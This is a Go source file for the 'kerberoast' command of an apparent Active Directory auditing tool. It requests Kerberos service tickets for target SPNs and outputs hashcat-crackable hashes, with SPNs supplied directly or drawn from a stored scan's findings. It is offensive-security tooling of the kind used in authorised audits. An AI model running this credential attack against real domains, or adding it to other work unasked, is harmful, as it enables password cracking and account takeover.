package main

import (
	"fmt"
	"os"
	"strings"

	"github.com/Adarsh-S-R/KeylineAD/internal/kerberoast"
	"github.com/Adarsh-S-R/KeylineAD/internal/model"
	"github.com/Adarsh-S-R/KeylineAD/internal/store"
	"github.com/spf13/cobra"
)

func kerberoastCmd() *cobra.Command {
	cfg := &model.ScanConfig{}
	var (
		dbPath  string
		scanID  string
		spns    []string
		outFile string
	)
	cmd := &cobra.Command{
		Use:   "kerberoast",
		Short: "Request service tickets for SPNs and extract hashcat/john-crackable hashes (active, needs domain creds)",
		Long: "Kerberoasting: requests a Kerberos service ticket (TGS-REQ) for each given SPN using the\n" +
			"supplied domain credentials, then prints the still-service-key-encrypted part in\n" +
			"hashcat format (mode 13100 RC4, 19600 AES128, 19700 AES256) for offline cracking.\n" +
			"No special rights are needed - any authenticated account can request a ticket for\n" +
			"any SPN - and nothing here attempts to crack or decrypt a hash itself.\n\n" +
			"Give --spn directly, or --db/--scan-id to pull every SPN kad's own kad-auth-004\n" +
			"(Kerberoastable Accounts) finding already flagged in a stored scan.",
		RunE: func(cmd *cobra.Command, args []string) error {
			cmd.SilenceUsage = true
			targets := append([]string(nil), spns...)
			if scanID != "" {
				fromDB, err := spnsFromScan(dbPath, scanID)
				if err != nil {
					return err
				}
				targets = append(targets, fromDB...)
			}
			if len(targets) == 0 {
				return fmt.Errorf("no SPNs given: pass --spn or --db/--scan-id")
			}
			fmt.Fprintf(os.Stderr, "[*] Requesting %d service ticket(s) from %s as %s...\n", len(targets), cfg.Domain, cfg.Username)
			hashes, fails := kerberoast.Roast(cfg, targets)
			for _, f := range fails {
				fmt.Fprintf(os.Stderr, "[-] %s: %v\n", f.SPN, f.Err)
			}
			if len(hashes) == 0 {
				return fmt.Errorf("no hashes extracted (%d failure(s))", len(fails))
			}
			var out *os.File
			if outFile == "" || outFile == "-" {
				out = os.Stdout
			} else {
				f, err := os.Create(outFile)
				if err != nil {
					return fmt.Errorf("create %s: %w", outFile, err)
				}
				defer f.Close()
				out = f
			}
			for _, h := range hashes {
				fmt.Fprintln(out, h.Hashcat)
			}
			fmt.Fprintf(os.Stderr, "[+] Extracted %d hash(es), %d failure(s)\n", len(hashes), len(fails))
			return nil
		},
	}
	cmd.Flags().StringVarP(&cfg.Domain, "domain", "d", "", "Target domain FQDN (required)")
	cmd.Flags().StringVarP(&cfg.Server, "server", "s", "", "DC/KDC IP or FQDN (defaults to --domain)")
	cmd.Flags().StringVarP(&cfg.Username, "username", "u", "", "Username to authenticate as (required unless --ccache)")
	cmd.Flags().StringVarP(&cfg.Password, "password", "p", "", "Password")
	cmd.Flags().StringVar(&cfg.CCachePath, "ccache", "", "Kerberos .ccache path (already-authenticated TGT, no password needed)")
	cmd.Flags().StringSliceVar(&spns, "spn", nil, "SPN to request a ticket for (repeatable)")
	cmd.Flags().StringVar(&dbPath, "db", "keylinead.db", "SQLite database path, with --scan-id")
	cmd.Flags().StringVar(&scanID, "scan-id", "", "Pull every SPN from this stored scan's kad-auth-004 finding")
	cmd.Flags().StringVarP(&outFile, "output", "o", "", "Write hashes here (default: stdout)")
	_ = cmd.MarkFlagRequired("domain")
	return cmd
}

// spnsFromScan pulls the affected accounts' SPNs straight from the stored kad-auth-004
// (Kerberoastable Accounts) finding, so a user doesn't have to re-type what kad already found.
func spnsFromScan(dbPath, scanID string) ([]string, error) {
	st, err := store.Open(dbPath)
	if err != nil {
		return nil, fmt.Errorf("open sqlite %s: %w", dbPath, err)
	}
	defer st.Close()
	sr, _, _, err := st.GetScan(scanID)
	if err != nil {
		return nil, fmt.Errorf("load scan %s: %w", scanID, err)
	}
	if sr.ScanData == nil {
		return nil, fmt.Errorf("scan %s has no stored scan data", scanID)
	}
	gmsaDNs := map[string]bool{}
	for _, g := range sr.ScanData.GMSAs {
		if g.DN != "" {
			gmsaDNs[strings.ToLower(g.DN)] = true
		}
	}
	seen := map[string]bool{}
	var spns []string
	for _, a := range sr.ScanData.Accounts {
		if !a.IsEnabled || len(a.SPNs) == 0 || strings.EqualFold(a.SAMAccountName, "krbtgt") {
			continue
		}
		dn := strings.ToLower(a.DN)
		if strings.Contains(dn, "cn=managed service accounts,") || gmsaDNs[dn] {
			continue // gMSA: 240-byte auto-rotated password, never crackable
		}
		for _, spn := range a.SPNs {
			spn = strings.TrimSpace(spn)
			if spn == "" || seen[spn] {
				continue
			}
			seen[spn] = true
			spns = append(spns, spn)
		}
	}
	return spns, nil
}
